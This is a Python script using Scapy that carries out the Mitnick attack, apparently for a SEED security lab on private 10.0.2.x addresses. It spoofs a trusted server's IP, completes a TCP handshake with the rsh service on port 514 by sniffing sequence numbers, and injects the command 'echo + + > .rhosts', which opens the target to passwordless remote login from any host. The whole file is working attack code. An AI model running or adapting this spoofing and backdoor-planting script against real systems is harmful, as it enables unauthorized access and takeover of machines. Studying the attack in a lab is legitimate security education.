#!/usr/bin/python3
from scapy.all import *

# Enable raw sockets if needed
conf.L3socket = L3RawSocket

# Network roles
x_ip = "10.0.2.5"     # X-Terminal
srv_ip = "10.0.2.6"   # Trusted server (spoofed)

# Ports
x_port = 514
srv_port = 1023
back_conn_port = 1022

# Initial sequence number for spoofed trusted server
init_seq = 0x1000
rsh_data = f"{back_conn_port}\x00seed\x00seed\x00echo + + > .rhosts\x00"
data_len = len(rsh_data)

# To be updated inside spoof()
current_seq = [init_seq]  # Use list to modify inside nested functions

# Acknowledge null byte (1-byte payload from X-Terminal)
def ack_null_byte(pkt):
	if pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw):
		ip_layer = pkt[IP]
		tcp_layer = pkt[TCP]

			# Compute payload length using allowed header fields
		ip_total_len = ip_layer.len
		ip_hdr_len = ip_layer.ihl * 4
		tcp_hdr_len = tcp_layer.dataofs * 4
		payload_len = ip_total_len - ip_hdr_len - tcp_hdr_len

		if payload_len == 1:
			print("[+] Received null byte (\\x00), sending ACK...")

			ip = IP(src=srv_ip, dst=x_ip)
			tcp_ack = TCP(
				sport=srv_port,
				dport=x_port,
				flags='A',
				seq=current_seq[0],           # ACK after RSH data
				ack=tcp_layer.seq + 1         # ACK the null byte
			)
			send(ip / tcp_ack, verbose=1)
			print("[+] ACK for null byte sent.")


# Handle spoofing after SYN+ACK from X-Terminal
def spoof(pkt):
	if pkt.haslayer(TCP) and pkt[IP].src == x_ip and pkt[IP].dst == srv_ip:
		if pkt.haslayer(TCP) and pkt[TCP].flags == 0x12:  # SYN+ACK
			print(f"[+] Caught SYN+ACK from {pkt[IP].src}")
			seq_num = pkt[TCP].seq
			ack_num = pkt[TCP].ack  # Should equal init_seq + 1

			print(f"[+] seq: {seq_num}, ack: {ack_num}")

			# --- Step 1: Spoofed ACK ---
			ip_ack = IP(src=srv_ip, dst=x_ip)
			tcp_ack = TCP(
				sport=srv_port,
				dport=x_port,
				flags='A',
				seq=ack_num,             # = init_seq + 1
				ack=seq_num + 1
			)
			send(ip_ack / tcp_ack, verbose=1)
			print("[+] Spoofed ACK sent.")
			current_seq[0] = ack_num  # init_seq + 1

			# --- Step 2: RSH data ---
			ip_data = IP(src=srv_ip, dst=x_ip)
			tcp_data = TCP(
				sport=srv_port,
				dport=x_port,
				flags='PA',
				seq=current_seq[0],
				ack=seq_num + 1
			)
			send(ip_data / tcp_data / rsh_data, verbose=1)
			print("[+] Spoofed RSH data sent.")
			current_seq[0] += data_len  # update to include sent payload

			# Step 3: Wait for 1-byte null response and ACK it
			sniff(filter=f"tcp and src host {x_ip} and dst host {srv_ip} and dst port {srv_port}",
				  prn=ack_null_byte, iface="enp0s3", store=0, count=1)

# Main sniff for SYN+ACK from X-Terminal
filter_str = f"tcp and src host {x_ip} and dst host {srv_ip} and tcp[tcpflags] & 0x12 == 0x12"
sniff(filter=filter_str, prn=spoof, iface="enp0s3", store=0)

